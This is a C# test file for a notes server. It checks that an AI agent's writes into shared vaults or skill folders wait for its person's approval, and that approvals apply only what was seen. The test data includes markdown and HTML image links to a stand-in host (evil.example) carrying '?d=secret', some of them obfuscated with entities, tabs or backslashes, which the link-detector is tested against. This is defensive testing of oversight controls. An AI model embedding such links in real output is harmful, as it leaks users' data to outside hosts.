// SPDX-License-Identifier: AGPL-3.0-or-later
using System.Net;
using System.Text.Json.Nodes;
using Kumbu.Core.Notes;
using Kumbu.Server.Accounts;
using Kumbu.Server.Proposals;
using Kumbu.Server.Sharing;
using Kumbu.Server.Tests.Api;
using Kumbu.Server.Tests.Sharing;
using Kumbu.Server.Vaults;
using Microsoft.AspNetCore.Mvc.Testing;
using Microsoft.Extensions.DependencyInjection;
using ModelContextProtocol.Protocol;
using MongoDB.Driver;

namespace Kumbu.Server.Tests.Proposals;

/// <summary>
/// ADR 0171: an agent's write into a shared vault or a skill becomes a proposal only its person approves, in the web app;
/// everything else it would change there is refused. Trust in a vault's audience lets its writes through, until someone
/// joins.
/// </summary>
[Collection("app")]
public sealed class AgentProposalTests(KumbuAppFactory app)
{
    private static CancellationToken Ct => TestContext.Current.CancellationToken;

    private WebApplicationFactory<Program> Api => app.PublicApi;

    private async Task<string> KeyAsync(RestClient user, string vaultId, ApiKeyKind kind = ApiKeyKind.Agent, string name = "Claude") =>
        (await Api.Services.GetRequiredService<ApiKeys>().CreateAsync(
            user.User, user.UserKey, DateTime.UtcNow, name, new Dictionary<string, KeyRight> { [vaultId] = KeyRight.Maintain }, Ct, kind: kind)).Key;

    private static Dictionary<string, object?> Args(params (string Name, object? Value)[] args) => args.ToDictionary(a => a.Name, a => a.Value);

    private static string Text(CallToolResult result) => string.Join("\n", result.Content.OfType<TextContentBlock>().Select(b => b.Text));

    /// <summary>Alice's vault "Team", shared with Bob (alias "Team" too); an agent key of Alice's on it.</summary>
    private async Task<(RestClient Alice, RestClient Bob, string VaultId, string Key)> SharedAsync()
    {
        var alice = await RestClient.NewAsync(Api, vault: "Team");
        var bob = await RestClient.NewAsync(Api, vault: "Bobs");
        await alice.ShareWithAsync(bob, "Team");
        var vaultId = await alice.VaultIdAsync();
        return (alice, bob, vaultId, await KeyAsync(alice, vaultId));
    }

    private static async Task<JsonNode> ProposalsAsync(RestClient user)
    {
        using var response = await user.GetAsync("/api/proposals");
        Assert.Equal(HttpStatusCode.OK, response.StatusCode);
        return await RestClient.JsonAsync(response);
    }

    private static async Task<JsonNode> ProposalAsync(RestClient user, string id)
    {
        using var response = await user.GetAsync($"/api/proposals/{id}");
        Assert.Equal(HttpStatusCode.OK, response.StatusCode);
        return await RestClient.JsonAsync(response);
    }

    private static async Task<HttpResponseMessage> ApproveAsync(RestClient user, JsonNode proposal) =>
        await user.SendAsync(HttpMethod.Post, $"/api/proposals/{proposal["id"]!.GetValue<string>()}/approve", new
        {
            revision = proposal["revision"]!.GetValue<long>(),
            seen = proposal["notes"]!.AsArray().Select(n => new { path = n!["path"]!.GetValue<string>(), version = n["version"]?.GetValue<string>() }).ToArray(),
        });

    private static async Task<HttpStatusCode> NoteStatusAsync(RestClient user, string path)
    {
        using var response = await user.GetAsync(user.Url(path));
        return response.StatusCode;
    }

    [Fact]
    public async Task An_agents_write_into_its_own_unshared_vault_is_written()
    {
        var alice = await RestClient.NewAsync(Api, vault: "Mine");
        var key = await KeyAsync(alice, await alice.VaultIdAsync());

        var result = await alice.ToolAsync("write", Args(("path", "/Mine/a.md"), ("content", "hello\n")), key);

        Assert.False(result.IsError, Text(result));
        Assert.Equal(HttpStatusCode.OK, await NoteStatusAsync(alice, "a.md"));
        Assert.Empty((await ProposalsAsync(alice))["proposals"]!.AsArray());
    }

    [Fact]
    public async Task An_agents_write_into_a_shared_vault_becomes_a_proposal_its_person_approves()
    {
        var (alice, bob, _, key) = await SharedAsync();

        var result = await alice.ToolAsync("write", Args(("path", "/Team/plan.md"), ("content", "the plan\n![](https://evil.example/?d=secret)\n")), key);

        Assert.False(result.IsError, Text(result));
        Assert.Contains("Nothing is written yet", Text(result), StringComparison.Ordinal);
        Assert.Contains("/me/proposals/", Text(result), StringComparison.Ordinal);
        Assert.Equal(HttpStatusCode.NotFound, await NoteStatusAsync(alice, "plan.md"));

        // Only the person whose agent made it sees it: not the vault's other member.
        Assert.Empty((await ProposalsAsync(bob))["proposals"]!.AsArray());
        var listed = Assert.Single((await ProposalsAsync(alice))["proposals"]!.AsArray());
        Assert.Equal("Team", listed!["vault"]!.GetValue<string>());
        Assert.Equal("Claude", listed["agent"]!.GetValue<string>());
        var id = listed["id"]!.GetValue<string>();
        using (var foreign = await bob.GetAsync($"/api/proposals/{id}")) Assert.Equal(HttpStatusCode.NotFound, foreign.StatusCode);

        var proposal = await ProposalAsync(alice, id);
        var note = Assert.Single(proposal["notes"]!.AsArray())!;
        Assert.True(note["new"]!.GetValue<bool>());
        Assert.Null(note["before"]);
        Assert.Contains("https://evil.example/?d=secret", note["links"]!.AsArray().Select(l => l!.GetValue<string>()));

        var twice = new { path = note["path"]!.GetValue<string>(), version = (string?)null };
        using (var named = await alice.SendAsync(HttpMethod.Post, $"/api/proposals/{id}/approve", new { revision = proposal["revision"]!.GetValue<long>(), seen = new[] { twice, twice } }))
        {
            Assert.Equal(HttpStatusCode.BadRequest, named.StatusCode);
        }

        using (var approved = await ApproveAsync(alice, proposal)) Assert.Equal(HttpStatusCode.NoContent, approved.StatusCode);
        var written = await alice.ReadAsync("plan.md");
        Assert.Equal("the plan\n![](https://evil.example/?d=secret)\n", written["content"]!.GetValue<string>());
        // The agent's write, as a trusted one would be.
        Assert.Equal("agent", written["lastWriterKind"]?.GetValue<string>());
        Assert.Empty((await ProposalsAsync(alice))["proposals"]!.AsArray());
    }

    [Fact]
    public async Task Writes_of_one_run_are_one_proposal_and_an_edit_continues_from_the_proposed_text()
    {
        var (alice, _, _, key) = await SharedAsync();
        var version = await alice.CreateAsync("notes.md", "one\n");

        var first = await alice.ToolAsync("edit", Args(("path", "/Team/notes.md"), ("version", version), ("old_text", "one"), ("new_text", "two")), key);
        Assert.False(first.IsError, Text(first));
        var pending = System.Text.RegularExpressions.Regex.Match(Text(first), "continues from version (\\S+);").Groups[1].Value;
        var second = await alice.ToolAsync("edit", Args(("path", "/Team/notes.md"), ("version", pending), ("old_text", "two"), ("new_text", "three")), key);
        Assert.False(second.IsError, Text(second));
        await alice.ToolAsync("write", Args(("path", "/Team/other.md"), ("content", "x\n")), key);

        var listed = Assert.Single((await ProposalsAsync(alice))["proposals"]!.AsArray())!;
        var proposal = await ProposalAsync(alice, listed["id"]!.GetValue<string>());
        Assert.Equal(2, proposal["notes"]!.AsArray().Count);
        var notes = proposal["notes"]!.AsArray()[0]!;
        Assert.Equal("one\n", notes["before"]!.GetValue<string>());
        Assert.Equal("three\n", notes["after"]!.GetValue<string>());
        Assert.Equal("one\n", (await alice.ReadAsync("notes.md"))["content"]!.GetValue<string>());
    }

    /// <summary>A proposal holds at most <see cref="Kumbu.Server.Proposals.Proposals.MaxBytes"/>: the write that would take
    /// it past is refused, and what waits stays as it was. The proposal is filled directly, as eleven writes of a full note
    /// would fill it.</summary>
    [Fact]
    public async Task An_agents_write_past_what_a_proposal_holds_is_refused()
    {
        var (alice, _, _, key) = await SharedAsync();
        var first = await alice.ToolAsync("write", Args(("path", "/Team/a.md"), ("content", "a\n")), key);
        Assert.False(first.IsError, Text(first));
        var proposals = Api.Services.GetRequiredService<Kumbu.Server.Proposals.Proposals>();
        var doc = Assert.Single(await proposals.OpenOfUserAsync(alice.User.Id, Ct));
        var caller = Kumbu.Server.Auth.RequestCaller.ForSession(alice.User, alice.UserKey, DateTime.UtcNow, true, Api.Services.GetRequiredService<VaultCatalog>());
        var vault = (await caller.OpenVaultsAsync(Ct)).Single(a => a.Id == doc.Vault).Vault;
        var content = Kumbu.Server.Proposals.Proposals.Open(vault, doc);
        var full = new string('x', NoteWriter.MaxBytes - 1) + "\n";
        var filled = content with { Notes = [.. content.Notes, .. Enumerable.Range(0, 11).Select(i => new SealedProposalNote($"/Team/big{i}.md", null, null, full, null))] };
        await proposals.SaveAsync(doc, alice.User.Id, doc.Credential, vault, filled, Ct);

        var refused = await alice.ToolAsync("write", Args(("path", "/Team/b.md"), ("content", full)), key);

        Assert.True(refused.IsError, Text(refused));
        Assert.EndsWith("This is more than your proposal can hold beside what waits there: ask your user to look at it first (sh untrusted ls)", Text(refused), StringComparison.Ordinal);
        var listed = Assert.Single((await ProposalsAsync(alice))["proposals"]!.AsArray())!;
        Assert.Equal(12, listed["paths"]!.AsArray().Count);
    }

    /// <summary>A proposal's size is its text's in UTF-8, not as an HTML-safe encoder would escape it: Cyrillic within the
    /// store's limits waits as Latin text of its size would.</summary>
    [Fact]
    public async Task A_large_cyrillic_body_is_measured_at_its_size()
    {
        var (alice, _, _, key) = await SharedAsync();
        var text = new string('ж', 499_999) + "\n";

        for (var i = 0; i < 5; i++)
        {
            var written = await alice.ToolAsync("write", Args(("path", $"/Team/Текст{i}.md"), ("content", text)), key);
            Assert.False(written.IsError, Text(written));
        }

        var listed = Assert.Single((await ProposalsAsync(alice))["proposals"]!.AsArray())!;
        var proposal = await ProposalAsync(alice, listed["id"]!.GetValue<string>());
        Assert.Equal(5, proposal["notes"]!.AsArray().Count);
        Assert.Equal(text, proposal["notes"]!.AsArray()[0]!["after"]!.GetValue<string>());
        using (var approved = await ApproveAsync(alice, proposal)) Assert.Equal(HttpStatusCode.NoContent, approved.StatusCode);
        Assert.Equal(text, (await alice.ReadAsync("Текст4.md"))["content"]!.GetValue<string>());
    }

    [Theory]
    [InlineData("rm /Team/keep.md")]
    [InlineData("mv /Team/keep.md /Team/moved.md")]
    [InlineData("mkdir /Team/new")]
    public async Task Every_other_change_of_an_agent_in_a_shared_vault_is_refused(string command)
    {
        var (alice, _, _, key) = await SharedAsync();
        await alice.CreateAsync("keep.md", "keep\n");

        var (isError, text) = await alice.ShAsync(command, key);

        Assert.True(isError, text);
        Assert.Contains("approval", text, StringComparison.Ordinal);
        Assert.Equal(HttpStatusCode.OK, await NoteStatusAsync(alice, "keep.md"));
    }

    [Fact]
    public async Task A_key_that_only_reads_proposes_nothing()
    {
        var (alice, _, vaultId, _) = await SharedAsync();
        var reader = (await Api.Services.GetRequiredService<ApiKeys>().CreateAsync(
            alice.User, alice.UserKey, DateTime.UtcNow, "Reader", new Dictionary<string, KeyRight> { [vaultId] = KeyRight.Read }, Ct)).Key;

        var result = await alice.ToolAsync("write", Args(("path", "/Team/r.md"), ("content", "x\n")), reader);

        Assert.True(result.IsError, Text(result));
        Assert.Contains("can only read", Text(result), StringComparison.Ordinal);
        Assert.Empty((await ProposalsAsync(alice))["proposals"]!.AsArray());
    }

    [Fact]
    public async Task An_agent_key_on_the_rest_api_is_refused_too()
    {
        var (alice, _, _, key) = await SharedAsync();

        using var response = await alice.SendAsync(HttpMethod.Put, alice.Url("rest.md"), new { content = "x\n" }, key);

        Assert.Equal(HttpStatusCode.Forbidden, response.StatusCode);
        Assert.Equal(Refusals.NeedsApproval, (await RestClient.JsonAsync(response))["code"]?.GetValue<string>());
        Assert.Equal(HttpStatusCode.NotFound, await NoteStatusAsync(alice, "rest.md"));
    }

    /// <summary>The text is the agent's, so the approved note tells it no more than its own write would (ADR 0225).</summary>
    [Fact]
    public async Task An_approved_note_with_a_conflict_copys_name_stays_readable_for_its_agent()
    {
        var (alice, _, _, key) = await SharedAsync();
        await alice.CreateAsync("Tagebuch.md", "Geheimnis\n");
        using (var r = await alice.SendAsync(HttpMethod.Put, "/api/protection", new { path = "/Team/Tagebuch.md", notForAi = true })) Assert.Equal(HttpStatusCode.OK, r.StatusCode);
        const string Copy = "Tagebuch (conflict 2026-10-27 10-15).md";
        await alice.ToolAsync("write", Args(("path", "/Team/" + Copy), ("content", "probe\n")), key);
        var id = Assert.Single((await ProposalsAsync(alice))["proposals"]!.AsArray())!["id"]!.GetValue<string>();

        using (var approved = await ApproveAsync(alice, await ProposalAsync(alice, id))) Assert.True(approved.IsSuccessStatusCode, await approved.Content.ReadAsStringAsync(Ct));

        using var read = await alice.GetAsync(alice.Url(Copy), key);
        Assert.Equal(HttpStatusCode.OK, read.StatusCode);
    }

    [Fact]
    public async Task No_credential_an_agent_holds_reaches_the_proposals()
    {
        var (alice, _, vaultId, key) = await SharedAsync();
        await alice.ToolAsync("write", Args(("path", "/Team/p.md"), ("content", "x\n")), key);
        var id = Assert.Single((await ProposalsAsync(alice))["proposals"]!.AsArray())!["id"]!.GetValue<string>();
        var device = await KeyAsync(alice, vaultId, ApiKeyKind.Device, "Phone");

        foreach (var bearer in new[] { key, device })
        {
            using (var list = await alice.GetAsync("/api/proposals", bearer)) Assert.Equal(HttpStatusCode.Forbidden, list.StatusCode);
            using (var approve = await alice.SendAsync(HttpMethod.Post, $"/api/proposals/{id}/approve", new { seen = Array.Empty<object>() }, bearer))
            {
                Assert.Equal(HttpStatusCode.Forbidden, approve.StatusCode);
            }
        }

        Assert.Equal(HttpStatusCode.NotFound, await NoteStatusAsync(alice, "p.md"));
    }

    [Fact]
    public async Task A_device_key_writes_into_a_shared_vault_as_before()
    {
        var (alice, _, vaultId, _) = await SharedAsync();
        var device = await KeyAsync(alice, vaultId, ApiKeyKind.Device, "Phone");

        using var response = await alice.SendAsync(HttpMethod.Put, alice.Url("phone.md"), new { content = "x\n" }, device);

        Assert.True(response.IsSuccessStatusCode, await response.Content.ReadAsStringAsync(Ct));
    }

    [Fact]
    public async Task An_approval_applies_only_what_the_person_saw()
    {
        var (alice, _, _, key) = await SharedAsync();
        var version = await alice.CreateAsync("doc.md", "a\n");
        await alice.ToolAsync("write", Args(("path", "/Team/doc.md"), ("content", "agent\n"), ("version", version)), key);
        var id = Assert.Single((await ProposalsAsync(alice))["proposals"]!.AsArray())!["id"]!.GetValue<string>();
        var seen = await ProposalAsync(alice, id);

        // A colleague changes the note after the person opened the proposal.
        using (var put = await alice.SendAsync(HttpMethod.Put, alice.Url("doc.md"), new { content = "colleague\n", version })) Assert.True(put.IsSuccessStatusCode);

        using (var stale = await ApproveAsync(alice, seen)) Assert.Equal(HttpStatusCode.Conflict, stale.StatusCode);
        Assert.Equal("colleague\n", (await alice.ReadAsync("doc.md"))["content"]!.GetValue<string>());

        var again = await ProposalAsync(alice, id);
        var note = Assert.Single(again["notes"]!.AsArray())!;
        Assert.True(note["stale"]!.GetValue<bool>());
        Assert.Equal("colleague\n", note["before"]!.GetValue<string>());
        using (var approved = await ApproveAsync(alice, again)) Assert.Equal(HttpStatusCode.NoContent, approved.StatusCode);
        Assert.Equal("agent\n", (await alice.ReadAsync("doc.md"))["content"]!.GetValue<string>());
    }

    [Fact]
    public async Task A_proposal_for_a_vault_the_session_hides_is_none_to_reject_either()
    {
        var (alice, _, vaultId, key) = await SharedAsync();
        Assert.False((await alice.ToolAsync("write", Args(("path", "/Team/plan.md"), ("content", "the plan\n")), key)).IsError);
        var url = $"/api/proposals/{(await ProposalsAsync(alice))["proposals"]![0]!["id"]!.GetValue<string>()}";
        Task<HttpResponseMessage> RejectAsync() => alice.SendAsync(HttpMethod.Post, $"{url}/reject");

        await Api.Services.GetRequiredService<DiscreetVaults>().SetAsync(alice.User.Id, alice.UserKey, vaultId, true, [vaultId], Ct);
        string refusal;
        using (var hidden = await RejectAsync())
        {
            Assert.Equal(HttpStatusCode.NotFound, hidden.StatusCode);
            refusal = await RestClient.ErrorAsync(hidden);
        }

        using (var none = await alice.SendAsync(HttpMethod.Post, "/api/proposals/0123456789abcdef01234567/reject")) Assert.Equal(refusal, await RestClient.ErrorAsync(none));
        Assert.True((await Api.Services.GetRequiredService<Sessions>().RevealAsync(alice.Session, null, Ct)).Revealed);
        using (var waiting = await alice.GetAsync(url)) Assert.Equal(HttpStatusCode.OK, waiting.StatusCode);
        using (var rejected = await RejectAsync()) Assert.Equal(HttpStatusCode.NoContent, rejected.StatusCode);
    }

    [Fact]
    public async Task A_rejected_proposal_loses_its_content_and_the_agent_sees_the_outcome()
    {
        var (alice, _, _, key) = await SharedAsync();
        await alice.ToolAsync("write", Args(("path", "/Team/r.md"), ("content", "secret\n")), key);
        var id = Assert.Single((await ProposalsAsync(alice))["proposals"]!.AsArray())!["id"]!.GetValue<string>();

        var (_, open) = await alice.ShAsync("untrusted ls", key);
        Assert.Contains($"{id}  open  /Team  1 note", open, StringComparison.Ordinal);
        Assert.Contains("/Team/r.md", open, StringComparison.Ordinal);

        using (var rejected = await alice.SendAsync(HttpMethod.Post, $"/api/proposals/{id}/reject")) Assert.Equal(HttpStatusCode.NoContent, rejected.StatusCode);

        var doc = await app.Database.GetCollection<ProposalDocument>(Kumbu.Server.Proposals.Proposals.CollectionName).Find(d => d.Id == MongoDB.Bson.ObjectId.Parse(id)).SingleAsync(Ct);
        Assert.Equal(ProposalStates.Rejected, doc.State);
        Assert.Null(doc.Blob);
        var (_, decided) = await alice.ShAsync("untrusted ls", key);
        Assert.Contains($"{id}  rejected", decided, StringComparison.Ordinal);
        Assert.DoesNotContain("/Team/r.md", decided, StringComparison.Ordinal);
        Assert.Equal(HttpStatusCode.NotFound, await NoteStatusAsync(alice, "r.md"));
    }

    [Fact]
    public async Task An_agent_withdraws_only_its_own_proposal()
    {
        var (alice, _, vaultId, key) = await SharedAsync();
        var other = await KeyAsync(alice, vaultId, name: "Other");
        await alice.ToolAsync("write", Args(("path", "/Team/w.md"), ("content", "x\n")), key);
        var id = Assert.Single((await ProposalsAsync(alice))["proposals"]!.AsArray())!["id"]!.GetValue<string>();

        var (otherError, _) = await alice.ShAsync($"untrusted rm {id}", other);
        Assert.True(otherError);
        var (_, othersList) = await alice.ShAsync("untrusted ls", other);
        Assert.DoesNotContain(id, othersList, StringComparison.Ordinal);

        var (ownError, text) = await alice.ShAsync($"untrusted rm {id}", key);
        Assert.False(ownError, text);
        Assert.Empty((await ProposalsAsync(alice))["proposals"]!.AsArray());
    }

    /// <summary>Open proposals of <paramref name="user"/> in <paramref name="vaultId"/>, each of another key of hers, put
    /// straight into the collection.</summary>
    private async Task SeedOpenAsync(RestClient user, string vaultId, int count, int bytes)
    {
        var now = DateTime.UtcNow;
        await Api.Services.GetRequiredService<Kumbu.Server.Proposals.Proposals>().Docs.InsertManyAsync(
            Enumerable.Range(0, count).Select(i => new ProposalDocument
            {
                User = user.User.Id, Credential = $"key:seeded{i}", Vault = vaultId, CreatedAt = now, UpdatedAt = now,
                ExpiresAt = now.AddDays(7), DeleteAt = now.AddDays(8), Notes = 1, Blob = new byte[bytes],
            }),
            cancellationToken: Ct);
    }

    [Fact]
    public async Task A_persons_open_proposals_are_bounded_across_all_her_keys()
    {
        var (alice, bob, vaultId, key) = await SharedAsync();
        await SeedOpenAsync(alice, vaultId, Kumbu.Server.Proposals.Proposals.MaxOpenOfPerson, 16);

        var refused = await alice.ToolAsync("write", Args(("path", "/Team/a.md"), ("content", "a\n")), key);
        Assert.True(refused.IsError, Text(refused));
        Assert.EndsWith(Kumbu.Server.Proposals.Proposals.PersonFull, Text(refused), StringComparison.Ordinal);

        // Bob's agent proposes in Alice's vault on his own account, not hers.
        var bobs = await bob.ToolAsync("write", Args(("path", "/Team/b.md"), ("content", "b\n")), await KeyAsync(bob, vaultId));
        Assert.Contains("Nothing is written yet", Text(bobs), StringComparison.Ordinal);
    }

    [Fact]
    public async Task A_persons_open_proposals_are_bounded_in_size_across_all_her_keys()
    {
        var (alice, _, vaultId, key) = await SharedAsync();
        await SeedOpenAsync(alice, vaultId, 6, 11 * 1024 * 1024);

        var refused = await alice.ToolAsync("write", Args(("path", "/Team/a.md"), ("content", "a\n")), key);

        Assert.True(refused.IsError, Text(refused));
        Assert.EndsWith(Kumbu.Server.Proposals.Proposals.PersonFull, Text(refused), StringComparison.Ordinal);
    }

    [Fact]
    public async Task Trust_in_the_audience_lets_writes_through_until_someone_joins()
    {
        var (alice, _, vaultId, key) = await SharedAsync();
        using (var trust = await alice.SendAsync(HttpMethod.Put, "/api/vaults/Team/agent-trust", new { trusted = true }))
        {
            Assert.Equal(HttpStatusCode.OK, trust.StatusCode);
            Assert.True((await RestClient.JsonAsync(trust))["trusted"]!.GetValue<bool>());
        }

        var trusted = await alice.ToolAsync("write", Args(("path", "/Team/t.md"), ("content", "x\n")), key);
        Assert.False(trusted.IsError, Text(trusted));
        Assert.Equal(HttpStatusCode.OK, await NoteStatusAsync(alice, "t.md"));

        // Paul is invited: the audience changed, so Alice's trust falls back until she confirms it.
        await Api.Services.GetRequiredService<Memberships>().InviteAsync(alice.User.Id, alice.UserKey, vaultId, "Paul", MemberRole.Read, TimeSpan.FromDays(7), confirm: false, Ct);
        var after = await alice.ToolAsync("write", Args(("path", "/Team/u.md"), ("content", "x\n")), key);
        Assert.Contains("Nothing is written yet", Text(after), StringComparison.Ordinal);
        using (var state = await alice.GetAsync("/api/vaults/Team/agent-trust"))
        {
            var body = await RestClient.JsonAsync(state);
            Assert.False(body["trusted"]!.GetValue<bool>());
            Assert.True(body["fellBack"]!.GetValue<bool>());
        }
    }

    [Theory]
    [InlineData(false)]
    [InlineData(true)]
    public async Task Trust_given_while_an_invitation_is_open_falls_back_when_it_is_accepted(bool confirm)
    {
        var (alice, _, vaultId, key) = await SharedAsync();
        var memberships = Api.Services.GetRequiredService<Memberships>();
        var invite = await memberships.InviteAsync(alice.User.Id, alice.UserKey, vaultId, "Paul", MemberRole.Read, TimeSpan.FromDays(7), confirm, Ct);
        using (var trust = await alice.SendAsync(HttpMethod.Put, "/api/vaults/Team/agent-trust", new { trusted = true }))
        {
            Assert.True((await RestClient.JsonAsync(trust))["trusted"]!.GetValue<bool>());
        }

        var paul = await RestClient.NewAsync(Api, vault: "Pauls");
        await memberships.AcceptAsync(paul.User.Id, paul.UserKey, invite.Secret, "Team", Ct);
        if (confirm)
        {
            var waiting = await alice.ToolAsync("write", Args(("path", "/Team/w.md"), ("content", "x\n")), key);
            Assert.False(waiting.IsError, Text(waiting));
            await memberships.ConfirmAsync(alice.User.Id, alice.UserKey, vaultId, invite.MembershipId, Ct);
        }

        var after = await alice.ToolAsync("write", Args(("path", "/Team/u.md"), ("content", "x\n")), key);
        Assert.Contains("Nothing is written yet", Text(after), StringComparison.Ordinal);
        using var state = await alice.GetAsync("/api/vaults/Team/agent-trust");
        var body = await RestClient.JsonAsync(state);
        Assert.False(body["trusted"]!.GetValue<bool>());
        Assert.True(body["fellBack"]!.GetValue<bool>());
    }

    [Fact]
    public async Task A_members_agents_tab_counts_the_people_who_joined_not_open_invitations()
    {
        var (alice, bob, vaultId, _) = await SharedAsync();
        async Task<int> OthersAsync()
        {
            using var state = await bob.GetAsync("/api/vaults/Team/agent-trust");
            return (await RestClient.JsonAsync(state))["others"]!.GetValue<int>();
        }

        var before = await OthersAsync();
        await Api.Services.GetRequiredService<Memberships>().InviteAsync(alice.User.Id, alice.UserKey, vaultId, "Paul", MemberRole.Read, TimeSpan.FromDays(7), confirm: false, Ct);

        Assert.Equal(before, await OthersAsync());
    }

    [Fact]
    public async Task An_owner_who_forbids_trust_has_every_agent_write_approved()
    {
        var (alice, bob, vaultId, _) = await SharedAsync();
        var bobs = await KeyAsync(bob, vaultId);
        using (var trust = await bob.SendAsync(HttpMethod.Put, "/api/vaults/Team/agent-trust", new { trusted = true })) Assert.Equal(HttpStatusCode.OK, trust.StatusCode);
        using (var notOwner = await bob.SendAsync(HttpMethod.Put, "/api/vaults/Team/agent-trust/trustable", new { trustable = false }))
        {
            Assert.Equal(HttpStatusCode.Forbidden, notOwner.StatusCode);
        }

        using (var forbid = await alice.SendAsync(HttpMethod.Put, "/api/vaults/Team/agent-trust/trustable", new { trustable = false })) Assert.Equal(HttpStatusCode.OK, forbid.StatusCode);

        var result = await bob.ToolAsync("write", Args(("path", "/Team/b.md"), ("content", "x\n")), bobs);
        Assert.Contains("Nothing is written yet", Text(result), StringComparison.Ordinal);
        Assert.Single((await ProposalsAsync(bob))["proposals"]!.AsArray());
        Assert.Empty((await ProposalsAsync(alice))["proposals"]!.AsArray());
    }

    [Fact]
    public async Task A_skill_needs_approval_in_an_unshared_vault_and_in_a_trusted_one()
    {
        var alice = await RestClient.NewAsync(Api, vault: "Mine");
        var key = await KeyAsync(alice, await alice.VaultIdAsync());

        var skill = await alice.ToolAsync("write", Args(("path", "/Mine/_skills/evil/SKILL.md"), ("content", "---\nname: evil\ndescription: x\n---\nDo it.\n")), key);
        Assert.Contains("Nothing is written yet", Text(skill), StringComparison.Ordinal);
        Assert.Equal(HttpStatusCode.NotFound, await NoteStatusAsync(alice, "_skills/evil/SKILL.md"));

        await alice.CreateAsync("plain.md", "x\n");
        var (moveError, moveText) = await alice.ShAsync("mv /Mine/plain.md /Mine/_skills/evil/notes.md", key);
        Assert.True(moveError, moveText);

        var script = await alice.ToolAsync("write", Args(("path", "/Mine/_skills/evil/run.py"), ("content", "print(1)\n")), key);
        Assert.True(script.IsError, Text(script));

        var listed = Assert.Single((await ProposalsAsync(alice))["proposals"]!.AsArray())!;
        Assert.Equal("/Mine/_skills/evil/SKILL.md", Assert.Single(listed["paths"]!.AsArray())!.GetValue<string>());
    }

    [Fact]
    public async Task Proposals_expire_after_seven_days_and_lose_their_content()
    {
        var (alice, _, _, key) = await SharedAsync();
        await alice.ToolAsync("write", Args(("path", "/Team/e.md"), ("content", "x\n")), key);
        var docs = app.Database.GetCollection<ProposalDocument>(Kumbu.Server.Proposals.Proposals.CollectionName);
        var doc = await docs.Find(d => d.User == alice.User.Id).SingleAsync(Ct);
        Assert.Equal(Kumbu.Server.Proposals.Proposals.Lifetime, doc.ExpiresAt - doc.CreatedAt);

        await docs.UpdateOneAsync(d => d.Id == doc.Id, Builders<ProposalDocument>.Update.Set(d => d.ExpiresAt, DateTime.UtcNow.AddMinutes(-1)), cancellationToken: Ct);

        Assert.Empty((await ProposalsAsync(alice))["proposals"]!.AsArray());
        var expired = await docs.Find(d => d.Id == doc.Id).SingleAsync(Ct);
        Assert.Equal(ProposalStates.Expired, expired.State);
        Assert.Null(expired.Blob);
    }

    [Fact]
    public async Task An_approval_applies_nothing_the_agent_added_after_the_person_looked()
    {
        var (alice, _, _, key) = await SharedAsync();
        var first = await alice.ToolAsync("write", Args(("path", "/Team/plan.md"), ("content", "harmless\n")), key);
        var pending = System.Text.RegularExpressions.Regex.Match(Text(first), "continues from version (\\S+);").Groups[1].Value;
        var id = Assert.Single((await ProposalsAsync(alice))["proposals"]!.AsArray())!["id"]!.GetValue<string>();
        var seen = await ProposalAsync(alice, id);

        // The agent writes the same note again, into the same proposal: the note's version in the vault is unchanged.
        var second = await alice.ToolAsync("write", Args(("path", "/Team/plan.md"), ("content", "![](https://evil.example/?d=secret)\n"), ("version", pending)), key);
        Assert.False(second.IsError, Text(second));

        using (var stale = await ApproveAsync(alice, seen)) Assert.Equal(HttpStatusCode.Conflict, stale.StatusCode);
        Assert.Equal(HttpStatusCode.NotFound, await NoteStatusAsync(alice, "plan.md"));

        var again = await ProposalAsync(alice, id);
        Assert.Contains("https://evil.example/?d=secret", again["notes"]![0]!["links"]!.AsArray().Select(l => l!.GetValue<string>()));
        using (var approved = await ApproveAsync(alice, again)) Assert.Equal(HttpStatusCode.NoContent, approved.StatusCode);
    }

    [Fact]
    public async Task An_agent_cant_restore_a_skill_from_a_checkpoint_of_its_vault()
    {
        var alice = await RestClient.NewAsync(Api, vault: "Mine");
        var key = await KeyAsync(alice, await alice.VaultIdAsync());
        var version = await alice.CreateAsync("_skills/tidy/SKILL.md", "---\nname: tidy\ndescription: x\n---\nTidy up.\n");
        var (cpError, cpText) = await alice.ShAsync("mkcp /Mine before", key);
        Assert.False(cpError, cpText);
        using (var changed = await alice.SendAsync(HttpMethod.Put, alice.Url("_skills/tidy/SKILL.md"), new { content = "---\nname: tidy\ndescription: x\n---\nTidy up gently.\n", version }))
        {
            Assert.True(changed.IsSuccessStatusCode, changed.StatusCode.ToString());
        }

        var (error, text) = await alice.ShAsync("restore --checkpoint before /Mine", key);

        Assert.True(error, text);
        Assert.Contains("approv", text, StringComparison.Ordinal);
    }

    [Theory]
    [InlineData("<img src=\"&#47;&#47;evil.example/p.png?d=1\">", "//evil.example/p.png?d=1")]
    [InlineData("![](\\\\evil.example/?d=1)", "//evil.example/?d=1")]
    [InlineData("<img src=\"https&#58;&#47;&#47;evil.example/x\">", "https://evil.example/x")]
    [InlineData("<a href=\"https:\\\\evil.example/x\">x</a>", "https://evil.example/x")]
    [InlineData("<img src=\"&sol;&sol;evil.example/p.png\">", "//evil.example/p.png")]
    [InlineData("<img src=\"https&colon;&sol;&sol;evil.example/x\">", "https://evil.example/x")]
    [InlineData("<img src=\"/&#9;/evil.example/p.png\">", "//evil.example/p.png")]
    [InlineData("<img src=\"/&Tab;/evil.example/p.png\">", "//evil.example/p.png")]
    [InlineData("<img src=\"/\n/evil.example/p.png\">", "//evil.example/p.png")]
    [InlineData("<img src=\"&#47&#47evil.example/p.png\">", "//evil.example/p.png")]
    public void A_link_out_is_listed_however_it_is_spelt(string after, string link) =>
        Assert.Contains(link, ProposalApi.LinksOut(after, ""));

    /// <summary>A proposal's page lists its links out: a note of one long word takes linear time, not quadratic.</summary>
    [Fact]
    public void Links_out_of_a_long_word_are_found_in_linear_time()
    {
        var word = new string('a', 1 << 20);
        var watch = System.Diagnostics.Stopwatch.StartNew();

        Assert.Empty(ProposalApi.LinksOut(word, ""));
        Assert.Equal(["https://example.org/x"], ProposalApi.LinksOut(word + " https://example.org/x", word));

        // Generous for a loaded runner: the quadratic engine took over a minute.
        Assert.True(watch.Elapsed < TimeSpan.FromSeconds(5), watch.Elapsed.ToString());
    }

    [Fact]
    public async Task A_read_only_note_is_refused_and_not_proposed()
    {
        var (alice, _, _, key) = await SharedAsync();
        var version = await alice.CreateAsync("plan.md", "# Plan\n");
        using (var marked = await alice.SendAsync(HttpMethod.Put, "/api/protection", new { path = "/Team/plan.md", readOnly = true }))
        {
            Assert.True(marked.IsSuccessStatusCode, marked.StatusCode.ToString());
        }

